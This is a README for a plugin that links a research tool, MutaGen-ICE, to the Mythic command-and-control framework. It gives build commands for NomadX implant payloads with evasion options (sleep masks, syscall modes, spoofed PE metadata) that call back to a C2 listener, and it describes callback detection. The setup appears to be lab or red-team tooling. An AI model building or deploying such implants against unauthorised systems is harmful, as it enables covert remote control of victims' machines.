# mythic-nomadx

Mythic integration plugin for MutaGen-ICE, targeting the **NomadX** Zig agent
with Mythic's built-in **http** C2 profile.

## Contents

| File | Purpose |
| --- | --- |
| `callback.py` | `mythic-nomadx` (alias `nomadx`) callback plugin: queries Mythic's Hasura GraphQL API and detects new NomadX callbacks/sessions for `functionality_check`. |
| `build_mythic_payload.py` | Builds a NomadX (http) payload through the Mythic REST/GraphQL API, polls until the build finishes, and optionally downloads the resulting exe/dll/shellcode. |
| `agent_compile.py` | Entry-point wrapper around `build_mythic_payload.py` (same role as AdaptixC2/Xenon's `agent_compile.py`). |
| `requirements.txt` | Third-party Python dependency for `callback.py` and `build_mythic_payload.py` (`python-dotenv`). |
| `config.json` | Example MutaGen-ICE project config using the running Mythic/NomadX install. |
| `interfacing.md` | Notes about the Mythic API endpoints and HTTP profile parameters used. |

## Python dependencies

The callback plugin and build tool parse Mythic's `.env` file with
`python-dotenv` instead of a hand-written parser. Install its requirements into
the repository virtual environment:

```bash
uv pip install --python .venv/bin/python -r plugin/mythic-nomadx/requirements.txt
# or: .venv/bin/python -m pip install -r plugin/mythic-nomadx/requirements.txt
```

## Differences from mythic-xenon

- **C2 profile is `http`, not `httpx`.** There is no uploaded `raw_c2_config`
  variation file. The tool sends the HTTP profile parameters directly:
  `callback_host`, `callback_port`, `get_uri`, `post_uri`, `query_path_name`,
  `headers`, `AESPSK`, `encrypted_exchange_check`, `callback_interval`,
  `callback_jitter`, `killdate`, and optional proxy fields.
- `get_uri`/`post_uri` must not have a leading slash (the HTTP profile rejects
  them). The defaults are the profile defaults `index` and `data`.
- NomadX has its own build parameters (`output_type`, `sleep_mask`,
  `syscall_mode`, injection options, PE metadata, anti-* guardrails, etc.).
  `build_mythic_payload.py` exposes them as CLI flags matching the payload
  type's names.
- NomadX sets `supports_dynamic_loading = False`, so Mythic attaches all of its
  registered commands to every payload regardless of `--commands`. The
  `--commands` flag is accepted for interface parity, but the payload still
  contains the full registered command set (including `exit`). Its core smoke
  commands are `pwd`, `whoami`, `shell`, `ls`, `cat`, `cd`, `ps`, `sleep`.

## Build tool

```bash
plugin/mythic-nomadx/build_mythic_payload.py \
  --callback-host http://192.168.88.13 \
  --callback-port 80 \
  --out dist/nomadx.exe
```

Credentials default to `MYTHIC_ADMIN_USER`, `MYTHIC_ADMIN_PASSWORD`, and
`HASURA_SECRET` from the environment, falling back to `~/repos/mythic/.env`
(or `--env-file` / `MYTHIC_ENV_FILE`).

Useful options:

```bash
plugin/mythic-nomadx/build_mythic_payload.py --help
plugin/mythic-nomadx/build_mythic_payload.py \
  --callback-host http://192.168.88.13 \
  --callback-port 80 \
  --callback-interval 2 \
  --callback-jitter 23 \
  --output-type exe \
  --sleep-mask ekko \
  --syscall-mode none --no-use-direct-syscalls \
  --pe-company Test --pe-product Test \
  --out dist/nomadx.exe
```

The exporter/tool returns non-zero if the build phase is not `success`, and
prints build message/stdout/stderr plus the download URL.

### Building modified NomadX source

For MutaGen-ICE experiments, pass the worktree's NomadX tree with `--source`.
The tool syncs only the compiled/embedded entries (`build.zig`,
`build.zig.zon`, `src/`, `nomadx/custom-donut/`) into the host-mounted Mythic
service directory during the build and restores the original entries
afterwards, leaving `main.py`, `tools/`, and `nomadx/mythic/` untouched:

```bash
plugin/mythic-nomadx/agent_compile.py \
  --source . \
  --install-dir /home/dobin/repos/mythic/InstalledServices/nomadx \
  --callback-host http://192.168.88.13 \
  --callback-port 80 \
  --out dist/nomadx.exe
```

Use `--keep-source` to leave the synced source in place instead of restoring
it. When `--source` is omitted, the existing Mythic service source is used.

## Starting the C2 server

Start Mythic and configure the `http` profile listener in the background:

```bash
.venv/bin/python plugin/mythic-nomadx/start_c2.py
# if Docker requires root:
.venv/bin/python plugin/mythic-nomadx/start_c2.py --sudo
```

The script starts the Mythic core containers, the installed `http` profile and
the `nomadx` service with `mythic-cli`, and ensures the `http` profile config
(`InstalledServices/http/.../config.json`) has a plain-HTTP listener on the
callback port from `build_command` (default port 80). Use `--status` / `--stop`
to inspect or stop the profile/agent services. `--mythic-dir` or `MYTHIC_DIR`
can override the default `~/repos/mythic` location.

## Callback plugin

`functionality_check.callback` options:

| Option | Default | Meaning |
| --- | --- | --- |
| `type` | — | `mythic-nomadx` (or alias `nomadx`). |
| `hasura_url` | `http://127.0.0.1:8080/v1/graphql` | Mythic Hasura GraphQL endpoint. |
| `hasura_secret` | `HASURA_SECRET` / `~/repos/mythic/.env` | Hasura admin secret (`x-hasura-admin-secret`). |
| `base_url` | `https://127.0.0.1:7443` | Mythic API URL (accepted for config compatibility). |
| `verify_tls` | `false` | Verify TLS certs when Hasura is HTTPS. |
| `request_timeout_s` | `10` | Per-request timeout. |
| `operation_id` | unset | Optional Mythic operation ID filter. |
| `payload_type` | `nomadx` | Payload type filter; set to `""` to disable filtering. |
| `timeout_s` | `30` | How long to wait for a new callback. |
| `poll_interval_s` | `1` | Polling interval. |

The plugin never queries crypto key columns; returned callback dictionaries
only contain identity/telemetry fields plus `payload_uuid` and `payload_type`.

## Example config

`config.json` uses:
- source: `/home/dobin/repos/NomadX`
- work tree (isolated from other projects): `projects/mythic_nomadx_verify/`
- build: `plugin/mythic-nomadx/agent_compile.py` with `--source .`
- output: `dist/nomadx.exe`
- callback detection: `type: "mythic-nomadx"`, `payload_type: "nomadx"`
- listener: HTTP profile on `http://192.168.88.13:80`

Run with:

```bash
python -m mutagen_ice.cli init plugin/mythic-nomadx/config.json
python -m mutagen_ice.cli run plugin/mythic-nomadx/config.json
```
